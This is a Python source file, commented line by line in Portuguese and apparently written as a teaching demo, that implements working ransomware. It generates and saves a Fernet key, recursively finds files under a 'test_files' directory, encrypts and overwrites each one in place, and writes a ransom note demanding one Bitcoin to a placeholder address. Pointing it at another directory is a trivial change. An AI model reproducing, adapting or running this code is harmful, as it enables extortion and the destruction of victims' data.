# Importa a classe Fernet da biblioteca cryptography para criptografia simétrica
from cryptography.fernet import Fernet
# Importa o módulo os para operações do sistema de arquivos
import os

#1. Gerar uma chave de criptografia e salvar

# Define a função para gerar uma chave de criptografia
def gerar_chave():
    # Gera uma chave aleatória usando Fernet
    chave = Fernet.generate_key()
    # Abre o arquivo "chave.key" em modo de escrita binária
    with open("chave.key", "wb") as chave_file:
        # Escreve a chave gerada no arquivo
        chave_file.write(chave)

#2. Carregar a chave de criptografia

# Define a função para carregar a chave de criptografia do arquivo
def carregar_chave():
    # Abre o arquivo "chave.key" em modo de leitura binária e retorna o conteúdo
    return open("chave.key", "rb").read()

#3. Criptografar os arquivos

# Define a função para criptografar um arquivo específico
def criptografar_arquivo(arquivo, chave):
    # Cria um objeto Fernet com a chave fornecida
    f = Fernet(chave)
    # Abre o arquivo em modo de leitura binária
    with open(arquivo, "rb") as file:
        # Lê todo o conteúdo do arquivo
        dados = file.read()
    # Criptografa os dados lidos
    dados_encriptados = f.encrypt(dados)
    # Abre o arquivo em modo de escrita binária (sobrescreve o original)
    with open(arquivo, "wb") as file:
        # Escreve os dados criptografados de volta no arquivo
        file.write(dados_encriptados)
        
#4. Encontrar arquivos para criptografar

# Define a função para encontrar arquivos no diretório especificado
def encontrar_arquivos(diretorio):
    # Inicializa uma lista vazia para armazenar os caminhos dos arquivos
    lista = []
    # Percorre recursivamente o diretório usando os.walk
    for raiz, _, arquivos in os.walk(diretorio):
        # Para cada arquivo na lista de arquivos
        for nome in arquivos:
            # Junta o caminho da raiz com o nome do arquivo
            caminho = os.path.join(raiz, nome)
            # Verifica se o arquivo não é o próprio script e não termina com .key
            if nome != "ransomware.py" and not nome.endswith(".key"):
                # Adiciona o caminho à lista
                lista.append(caminho)
    # Retorna a lista de arquivos encontrados
    return lista

#5. Mensagem de resgate
# Define a função para criar uma mensagem de resgate
def criar_mensagem_resgate():
    # Define o texto da mensagem de resgate
    mensagem = """
    Seus arquivos foram criptografados!
    Para recuperar seus arquivos, envie 1 Bitcoin para o endereço abaixo:
    [ENDEREÇO DE BITCOIN]
    Após o pagamento, entre em contato conosco para obter a chave de descriptografia.
    """
    # Abre o arquivo "mensagem_resgate.txt" em modo de escrita de texto
    with open("mensagem_resgate.txt", "w") as file:
        # Escreve a mensagem no arquivo
        file.write(mensagem)
        
#6. Função principal
# Define a função principal que executa o ransomware
def main():
    # Chama a função para gerar a chave
    gerar_chave()
    # Carrega a chave gerada
    chave = carregar_chave()
    # Encontra os arquivos no diretório "test_files"
    arquivos = encontrar_arquivos("test_files")
    # Para cada arquivo encontrado
    for arquivo in arquivos:
        # Criptografa o arquivo usando a chave
        criptografar_arquivo(arquivo, chave)
    # Cria a mensagem de resgate
    criar_mensagem_resgate()
    # Imprime uma mensagem de sucesso
    print("Ransomware executado com sucesso. Seus arquivos foram criptografados.")

# Verifica se o script está sendo executado diretamente
if __name__ == "__main__":
    # Chama a função principal
    main()